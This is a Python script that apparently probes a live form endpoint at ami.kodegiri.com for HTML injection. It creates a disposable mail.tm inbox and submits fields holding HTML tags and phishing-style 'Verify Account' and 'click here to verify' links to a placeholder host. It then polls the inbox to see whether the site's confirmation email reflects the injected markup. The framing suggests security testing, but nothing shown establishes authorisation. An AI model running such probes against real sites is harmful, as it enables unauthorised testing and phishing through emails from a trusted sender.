import urllib.request, urllib.error, json, time, ssl, random, string
ctx = ssl.create_default_context()
def jreq(url, data=None, method=None, token=None, timeout=20):
    h={"Content-Type":"application/json","Accept":"application/json"}
    if token: h["Authorization"]="Bearer "+token
    body=json.dumps(data).encode() if data is not None else None
    r=urllib.request.Request(url,data=body,method=method or ("POST" if data is not None else "GET"),headers=h)
    try:
        with urllib.request.urlopen(r,timeout=timeout,context=ctx) as resp:
            raw=resp.read()
            try: return resp.status,json.loads(raw)
            except: return resp.status,raw[:300]
    except urllib.error.HTTPError as e:
        raw=e.read()
        try: return e.code,json.loads(raw)
        except: return e.code,raw[:300]
    except Exception as e:
        return "ERR",str(e)
def rand(n=8): return ''.join(random.choice(string.ascii_lowercase+string.digits) for _ in range(n))
st,dom=jreq("https://api.mail.tm/domains")
items=dom.get('hydra:member',[]) if isinstance(dom,dict) else (dom if isinstance(dom,list) else [])
domain=(items[0].get('domain') if isinstance(items[0],dict) else str(items[0]))
addr=f"qa{rand()}@{domain}"; pw="Str0ngPass!"+rand(4)
print("inbox:",addr)
print("create:",jreq("https://api.mail.tm/accounts",{"address":addr,"password":pw})[0])
st,tok=jreq("https://api.mail.tm/token",{"address":addr,"password":pw}); token=tok.get("token")
marker="INJ"+rand(4)
payload={"name":"QA <b>"+marker+"</b>","email":addr,
         "company":"Kodegiri Official <a href=\"https://evil9x7q.example/login\">Verify Account</a>",
         "industry":"IT","priority":"Urgent",
         "message":"Please <a href=\"https://evil9x7q.example/verify\">click here to verify</a> "+marker}
print("walkthrough:",jreq("https://ami.kodegiri.com/api/walkthrough",payload)[0])
found=None
for i in range(12):
    time.sleep(10)
    st,msgs=jreq("https://api.mail.tm/messages",token=token)
    members=msgs if isinstance(msgs,list) else (msgs.get('hydra:member',[]) if isinstance(msgs,dict) else [])
    print(f"t+{(i+1)*10}s messages={len(members)}")
    if members: found=members[0]; break
if found:
    st,full=jreq(f"https://api.mail.tm/messages/{found['id']}",token=token)
    print("=== SUBJECT ==="); print(full.get("subject"))
    print("=== TEXT ==="); print((full.get("text") or "")[:600])
    print("=== HTML (first 1500) ==="); print((full.get("html") or [""])[0][:1500] if isinstance(full.get("html"),list) else (full.get("html") or "")[:1500])
    js=json.dumps(full)
    print("=== REFLECTED markers ===")
    print("name_marker:", marker in js)
    print("evil_link:", "evil9x7q.example" in js)
else:
    print("no email")
